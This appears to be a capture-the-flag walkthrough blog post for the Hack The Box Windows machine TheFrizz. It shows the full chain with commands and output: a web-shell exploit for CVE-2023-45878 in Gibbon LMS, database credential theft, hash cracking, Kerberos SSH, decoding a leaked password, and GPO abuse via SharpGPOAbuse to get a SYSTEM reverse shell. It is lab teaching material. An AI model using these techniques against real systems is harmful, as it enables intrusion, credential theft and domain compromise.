---
title: "Hackthebox TheFrizz Walkthrough"
description: "Hackthebox TheFrizz Walkthrough"
date: 2026-11-26 10:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,TheFrizz,Walkthrough,Windows]
image :
    path : /assets/img/thefrizz/banner.png
---

- TheFrizz is a Windows Medium Level Machine running a Gibbon LMS on top of a domain controller . we exploit an unauthenticated file write in Gibbon to get code execution , loot the database for a crackable hash , authenticate over kerberos ssh for the user , recover a second account's password from a backup archive , and finally abuse GPO write rights to run a scheduled task as SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- as usual , starting with nmap .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/theFrizz]
└─$ nmap -sC -sV -p- 10.129.232.168 --min-rate=5000 -oN thefrizz.nmap
PORT      STATE SERVICE       VERSION
22/tcp    open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.58 (OpenSSL/3.1.3 PHP/8.2.12)
|_http-title: Did not follow redirect to http://frizzdc.frizz.htb/home/
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
445/tcp   open  microsoft-ds?
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: frizz.htb)
Service Info: Hosts: localhost, FRIZZDC; OS: Windows
```

- so it is a domain controller for frizz.htb with ssh and an apache web server . i added frizzdc.frizz.htb to my hosts file and browsed the site , which is a Gibbon LMS install .

![](/assets/img/thefrizz/20251217214821.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- Gibbon LMS is affected by CVE-2023-45878 , an unauthenticated arbitrary file write that drops a php web shell into the webroot . i grabbed a public exploit for it and used it to run commands , starting with reading the application config .

```
┌──(kali㉿kali)-[~/…/Labs/theFrizz/CVE-2023-45878/CVE-2023-45878]
└─$ python3 CVE-2023-45878.py -t frizzdc.frizz.htb -c "type config.php"
[+] Uploading web shell as torpuwju.php...
[+] Upload successful.
[+] Command output:
$databaseServer = 'localhost';
$databaseUsername = 'MrGibbonsDB';
$databasePassword = 'MisterGibbs!Parrot!?1';
$databaseName = 'gibbon';
```

- the config gave up the database credentials . since the xampp mysql client is sitting right there on disk i used it to dump the gibbonperson table , which holds the application users and their password hashes .

```
c:\xampp\mysql\bin\mysql.exe -uMrGibbonsDB -pMisterGibbs!Parrot!?1 gibbon -e 'select * from gibbonperson;'
```

```
| username            | f.frizzle                                                        |
| passwordStrong      | 067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03 |
| passwordStrongSalt  | /aACFhikmNopqrRTVz2489                                           |
```

- Gibbon stores its passwords as sha256($salt.$pass) which is hashcat mode 1420 . i fed it the hash and salt and rockyou cracked it quickly .

```
┌──(kali㉿kali)-[~/…/Hackthebox/Labs/theFrizz/CVE-2023-45878]
└─$ hashcat -m 1420 '067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03:/aACFhikmNopqrRTVz2489' /usr/share/wordlists/rockyou.txt 
067f746...b0b0c03:/aACFhikmNopqrRTVz2489:Jenni_Luvs_Magic23
Status...........: Cracked
```

```
f.frizzle:Jenni_Luvs_Magic23
```

- ssh on this box does not allow plain password auth , but kerberos is enabled , so i requested a TGT for f.frizzle with impacket and used it to ssh in with GSSAPI . before that i had to sync my clock with the DC so kerberos would not complain .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/theFrizz]
└─$ getTGT.py frizz.htb/f.frizzle:'Jenni_Luvs_Magic23'  
[*] Saving ticket in f.frizzle.ccache
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/theFrizz]
└─$ KRB5CCNAME=f.frizzle.ccache ssh -K f.frizzle@frizzdc.frizz.htb   
PowerShell 7.4.5
PS C:\Users\f.frizzle>
```

```
PS C:\$RECYCLE.BIN> type C:\Users\f.frizzle\Desktop\user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- digging around the filesystem i found a 7z archive of a WAPT ( software deployment ) install hiding in the recycle bin , and i pulled it down over http . inside its config i found an encoded wapt_password .

```
┌──(kali㉿kali)-[~/…/Labs/theFrizz/wapt/conf]
└─$ cat waptserver.ini
secret_key = ylPYfn9tTU9IDu9yssP2luKhjQijHKvtuxIzX9aWhPyYKtRO7tMSq5sEurdTwADJ
wapt_password = IXN1QmNpZ0BNZWhUZWQhUgo=
```

- that value is just base64 , so decoding it handed me a password , and matching it against the domain user list pointed at M.SchoolBus .

```
┌──(kali㉿kali)-[~/…/Labs/theFrizz/wapt/conf]
└─$ echo "IXN1QmNpZ0BNZWhUZWQhUgo=" | base64 -d 
!suBcig@MehTed!R
```

```
M.SchoolBus:!suBcig@MehTed!R
```

- bloodhound showed that M.SchoolBus is part of the Group Policy Creator Owners , which means we can create and link a GPO and abuse it . i got a TGT for the account , dropped SharpGPOAbuse on the box , created a GPO linked to the Domain Controllers OU and added an immediate scheduled task that fires a reverse shell as the computer account ( SYSTEM ) .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/theFrizz]
└─$ getTGT.py frizz.htb/m.schoolbus:'!suBcig@MehTed!R' 
[*] Saving ticket in m.schoolbus.ccache
```

```
PS C:\ProgramData> New-GPLINK -name "archtrmntor" -target "OU=DOMAIN CONTROLLERS,DC=FRIZZ,DC=HTB"
```

```
PS C:\ProgramData> .\SharpGPOAbuse.exe --AddComputerTask --GPOName "archtrmntor" --Author "archtrmntor" --TaskName "RevereShell" --Command "powershell.exe" --Arguments "powershell -e <base64 reverse shell>" --Force
[+] The GPO was modified to include a new immediate task. Wait for the GPO refresh cycle.
[+] Done!
```

- a quick gpupdate /force to speed up the refresh and my listener caught a SYSTEM shell .

```
PS C:\ProgramData> gpupdate /force                                                                                                                                              
Computer Policy update has completed successfully.
```

```
PS C:\Windows\system32> whoami
nt authority\system
PS C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
